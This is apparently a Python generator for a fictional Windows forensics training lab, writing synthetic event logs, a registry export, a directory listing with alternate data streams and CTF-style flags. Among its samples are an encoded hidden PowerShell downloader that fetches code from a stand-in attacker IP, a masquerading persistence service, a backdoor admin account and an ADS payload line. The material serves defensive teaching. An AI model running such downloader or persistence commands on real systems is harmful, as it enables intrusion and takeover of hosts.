#!/usr/bin/env python3
"""
generate_artifacts.py  --  SEC-100 Module 06 (Windows Basics) lab data generator.

Builds a small, synthetic set of Windows forensic artifacts that a learner can
analyse on ANY operating system (Linux, macOS, Windows) using only stdlib Python:

    samples/security_events.xml   Windows Security event log, exported as XML in
                                  the same <Event> schema that `wevtutil` / Event
                                  Viewer produce (readable with xml.etree).
    samples/security_events.csv   The same events flattened to CSV, as you would
                                  get from "Save All Events As..." in Event Viewer.
    samples/registry_export.reg   A .reg-style text export of selected registry
                                  keys (autoruns, a planted service).
    samples/dir_listing.txt       Output of `dir /r /s` showing files AND NTFS
                                  Alternate Data Streams (ADS).
    samples/system_info.txt       A short `systeminfo`-style host summary.

Everything here is FICTIONAL. The host, users, IP addresses and markers are
invented for this exercise. No OffSec content is reproduced.

Usage:
    python3 generate_artifacts.py            # (re)build ./samples
    python3 generate_artifacts.py --clean    # delete ./samples (teardown)

The data is fully deterministic, so regenerating always yields identical files.
"""

import argparse
import csv
import os
import shutil
import sys
from xml.sax.saxutils import escape

HERE = os.path.dirname(os.path.abspath(__file__))
SAMPLES = os.path.join(HERE, "samples")

COMPUTER = "WKSTN-07.corp.local"
DOMAIN = "CORP"

# ---------------------------------------------------------------------------
# The incident, as a timeline of Windows Security events.
#
# Story (all fictional): on 2026-11-03 an attacker at 10.10.14.22 brute-forces
# the "jdoe" account over RDP, logs in, runs an encoded PowerShell downloader,
# installs a masquerading service for persistence, and creates a backdoor local
# admin account. Autorun and ADS persistence are left behind on disk.
#
# Each event carries the structured fields Windows actually records, so the
# analysis skills transfer directly to real logs.
# ---------------------------------------------------------------------------

# Base64 of:  IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.22/u'); # SEC100-WIN{enc0ded_p0wershell}
ENCODED_PS = (
    "SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8v"
    "MTAuMTAuMTQuMjIvdScpOyAjIFNFQzEwMC1XSU57ZW5jMGRlZF9wMHdlcnNoZWxsfQ=="
)

EVENTS = [
    # record_id, time, event_id, level, provider, fields{}, message
    (4101, "2026-11-03T02:10:11.000Z", 4624, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "2",
      "IpAddress": "-", "LogonProcessName": "User32", "TargetLogonId": "0x1a0f2",
      "WorkstationName": "WKSTN-07"},
     "An account was successfully logged on. (console / normal morning login)"),

    (4102, "2026-11-03T02:14:02.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4103, "2026-11-03T02:14:09.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4104, "2026-11-03T02:14:15.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4105, "2026-11-03T02:14:22.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4106, "2026-11-03T02:14:29.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4107, "2026-11-03T02:14:36.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4108, "2026-11-03T02:14:43.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    (4109, "2026-11-03T02:14:50.000Z", 4625, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "FailureReason": "%%2313", "Status": "0xC000006D",
      "SubStatus": "0xC000006A", "WorkstationName": "KALI"},
     "An account failed to log on. (bad password)"),

    # The one that succeeds -- same source IP, Logon Type 10 (RemoteInteractive / RDP).
    (4110, "2026-11-03T02:15:03.000Z", 4624, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "jdoe", "TargetDomainName": DOMAIN, "LogonType": "10",
      "IpAddress": "10.10.14.22", "LogonProcessName": "User32",
      "TargetLogonId": "0x3a5f21", "AuthenticationPackageName": "Negotiate",
      "WorkstationName": "KALI"},
     "An account was successfully logged on. (RDP from 10.10.14.22)"),

    # Encoded PowerShell downloader.
    (4111, "2026-11-03T02:16:10.000Z", 4688, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"SubjectUserName": "jdoe", "SubjectDomainName": DOMAIN,
      "NewProcessId": "0x15b4", "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
      "ParentProcessName": "C:\\Windows\\explorer.exe", "TokenElevationType": "%%1936",
      "CommandLine": "powershell.exe -nop -w hidden -enc " + ENCODED_PS},
     "A new process has been created."),

    # Masquerading service installed for persistence.
    (4112, "2026-11-03T02:17:45.000Z", 7045, "Information",
     "Service Control Manager",
     {"ServiceName": "WinDefendUpd", "ImagePath": "C:\\Windows\\Temp\\svc_update.exe",
      "ServiceType": "user mode service", "StartType": "auto start",
      "AccountName": "LocalSystem"},
     "A new service was installed in the system."),

    # Backdoor local admin account created.
    (4113, "2026-11-03T02:18:30.000Z", 4720, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "support_adm", "TargetDomainName": "WKSTN-07",
      "SubjectUserName": "jdoe", "SubjectDomainName": DOMAIN,
      "SamAccountName": "support_adm", "DisplayName": "Support Admin"},
     "A user account was created."),

    # Added to local Administrators (4732).
    (4114, "2026-11-03T02:18:34.000Z", 4732, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "Administrators", "MemberName": "WKSTN-07\\support_adm",
      "SubjectUserName": "jdoe", "SubjectDomainName": DOMAIN},
     "A member was added to a security-enabled local group. (Administrators)"),

    # Audit log was cleared -- a classic anti-forensics tell (1102).
    (4115, "2026-11-03T02:21:00.000Z", 1102, "Information",
     "Microsoft-Windows-Eventlog",
     {"SubjectUserName": "support_adm", "SubjectDomainName": "WKSTN-07"},
     "The audit log was cleared. (attacker covering tracks)"),

    # A legitimate event AFTER the clear, to show logging resumed.
    (4116, "2026-11-03T06:02:11.000Z", 4624, "Information",
     "Microsoft-Windows-Security-Auditing",
     {"TargetUserName": "svc_backup", "TargetDomainName": DOMAIN, "LogonType": "4",
      "IpAddress": "-", "LogonProcessName": "Advapi", "TargetLogonId": "0x7bb10"},
     "An account was successfully logged on. (scheduled backup task)"),
]

FIELD_ORDER = [
    "SubjectUserName", "SubjectDomainName", "TargetUserName", "TargetDomainName",
    "SamAccountName", "DisplayName", "MemberName", "LogonType",
    "AuthenticationPackageName", "LogonProcessName", "IpAddress",
    "WorkstationName", "TargetLogonId", "FailureReason", "Status", "SubStatus",
    "NewProcessId", "NewProcessName", "ParentProcessName", "TokenElevationType",
    "CommandLine", "ServiceName", "ImagePath", "ServiceType", "StartType",
    "AccountName",
]


def ordered_fields(fields):
    items = [(k, fields[k]) for k in FIELD_ORDER if k in fields]
    # keep any unexpected keys, too
    items += [(k, v) for k, v in fields.items() if k not in FIELD_ORDER]
    return items


def write_xml(path):
    lines = ['<?xml version="1.0" encoding="utf-8"?>', "<Events>"]
    for rid, t, eid, level, provider, fields, msg in EVENTS:
        lines.append('  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">')
        lines.append("    <System>")
        lines.append('      <Provider Name="%s"/>' % escape(provider))
        lines.append("      <EventID>%d</EventID>" % eid)
        lines.append("      <Level>4</Level>")
        lines.append("      <Channel>Security</Channel>")
        lines.append("      <Computer>%s</Computer>" % escape(COMPUTER))
        lines.append('      <TimeCreated SystemTime="%s"/>' % t)
        lines.append("      <EventRecordID>%d</EventRecordID>" % rid)
        lines.append("    </System>")
        lines.append("    <EventData>")
        for k, v in ordered_fields(fields):
            lines.append('      <Data Name="%s">%s</Data>' % (escape(k), escape(str(v))))
        lines.append("    </EventData>")
        lines.append('    <RenderingInfo Culture="en-US"><Message>%s</Message><Level>%s</Level></RenderingInfo>'
                     % (escape(msg), level))
        lines.append("  </Event>")
    lines.append("</Events>")
    with open(path, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")


def write_csv(path):
    cols = ["RecordId", "TimeCreated", "EventId", "Level", "Provider",
            "Computer", "Account", "LogonType", "IpAddress", "Detail", "Message"]
    with open(path, "w", encoding="utf-8", newline="") as f:
        w = csv.writer(f)
        w.writerow(cols)
        for rid, t, eid, level, provider, fields, msg in EVENTS:
            account = (fields.get("TargetUserName")
                       or fields.get("SubjectUserName") or "")
            logon_type = fields.get("LogonType", "")
            ip = fields.get("IpAddress", "")
            # a compact "detail" column so the CSV alone is analysable
            detail_keys = ["TargetLogonId", "NewProcessName", "CommandLine",
                           "ServiceName", "ImagePath", "MemberName",
                           "SamAccountName", "Status"]
            detail = "; ".join("%s=%s" % (k, fields[k]) for k in detail_keys if k in fields)
            w.writerow([rid, t, eid, level, provider, COMPUTER,
                        account, logon_type, ip, detail, msg])


REG_EXPORT = r"""Windows Registry Editor Version 5.00

; Synthetic registry export for SEC-100 Module 06 lab. FICTIONAL host WKSTN-07.
; Exported keys of interest to a security analyst: persistence and services.

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run]
"SecurityHealth"="C:\\Windows\\System32\\SecurityHealthSystray.exe"
"OneDrive"="\"C:\\Users\\jdoe\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background"

[HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run]
"Updater"="C:\\Users\\jdoe\\AppData\\Roaming\\upd.exe"
"MarkerNote"="SEC100-WIN{autorun_runkey_persist}"

[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\WinDefendUpd]
"Type"=dword:00000010
"Start"=dword:00000002
"ImagePath"="C:\\Windows\\Temp\\svc_update.exe"
"ObjectName"="LocalSystem"
"DisplayName"="Windows Defender Update Helper"

[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Spooler]
"Type"=dword:00000110
"Start"=dword:00000002
"ImagePath"="C:\\Windows\\System32\\spoolsv.exe"
"ObjectName"="LocalSystem"
"DisplayName"="Print Spooler"
"""

DIR_LISTING = r""" Volume in drive C has no label.
 Volume Serial Number is 9C4E-7A1F

 Directory of C:\Users\jdoe\Downloads

11/03/2026  09:41 AM    <DIR>          .
11/03/2026  09:41 AM    <DIR>          ..
11/01/2026  04:18 PM           182,344 invoice.pdf
                                    118 invoice.pdf:payload.ps1:$DATA
11/02/2026  11:07 AM            24,900 quarterly_report.xlsx
11/03/2026  02:16 AM             1,045 notes.txt
                                     61 notes.txt:Zone.Identifier:$DATA
               3 File(s)        208,289 bytes

 Directory of C:\Windows\Temp

11/03/2026  02:17 AM            96,256 svc_update.exe
               1 File(s)         96,256 bytes

               Total Files Listed:
               4 File(s)        304,545 bytes
               4 Dir(s)  18,273,456,128 bytes free

; --- Stream contents captured with: more < "file:stream" ---
; invoice.pdf:payload.ps1
;   IEX (gc $env:APPDATA\upd.ps1 -Raw)  # SEC100-WIN{hidden_in_ads_9c4e}
; notes.txt:Zone.Identifier
;   [ZoneTransfer]
;   ZoneId=3
;   ReferrerUrl=http://10.10.14.22/
"""

SYSTEM_INFO = """Host Name:                 WKSTN-07
OS Name:                   Microsoft Windows 11 Pro
OS Version:                10.0.22631 N/A Build 22631
System Type:               x64-based PC
Domain:                    corp.local
Logon Server:              \\\\DC01
Hotfix(s):                 4 Hotfix(s) Installed. (last: KB5041585, 2026-08-14)
Network Card(s):           Ethernet: 10.10.20.17/24
"""


def build():
    os.makedirs(SAMPLES, exist_ok=True)
    write_xml(os.path.join(SAMPLES, "security_events.xml"))
    write_csv(os.path.join(SAMPLES, "security_events.csv"))
    with open(os.path.join(SAMPLES, "registry_export.reg"), "w", encoding="utf-8") as f:
        f.write(REG_EXPORT)
    with open(os.path.join(SAMPLES, "dir_listing.txt"), "w", encoding="utf-8") as f:
        f.write(DIR_LISTING)
    with open(os.path.join(SAMPLES, "system_info.txt"), "w", encoding="utf-8") as f:
        f.write(SYSTEM_INFO)
    print("Wrote %d artifacts to %s" % (5, SAMPLES))
    for name in sorted(os.listdir(SAMPLES)):
        print("  samples/%s" % name)


def clean():
    if os.path.isdir(SAMPLES):
        shutil.rmtree(SAMPLES)
        print("Removed %s" % SAMPLES)
    else:
        print("Nothing to remove (%s does not exist)" % SAMPLES)


def main(argv):
    ap = argparse.ArgumentParser(description="Generate SEC-100 M06 Windows lab artifacts.")
    ap.add_argument("--clean", action="store_true", help="delete ./samples and exit")
    args = ap.parse_args(argv)
    if args.clean:
        clean()
    else:
        build()


if __name__ == "__main__":
    main(sys.argv[1:])
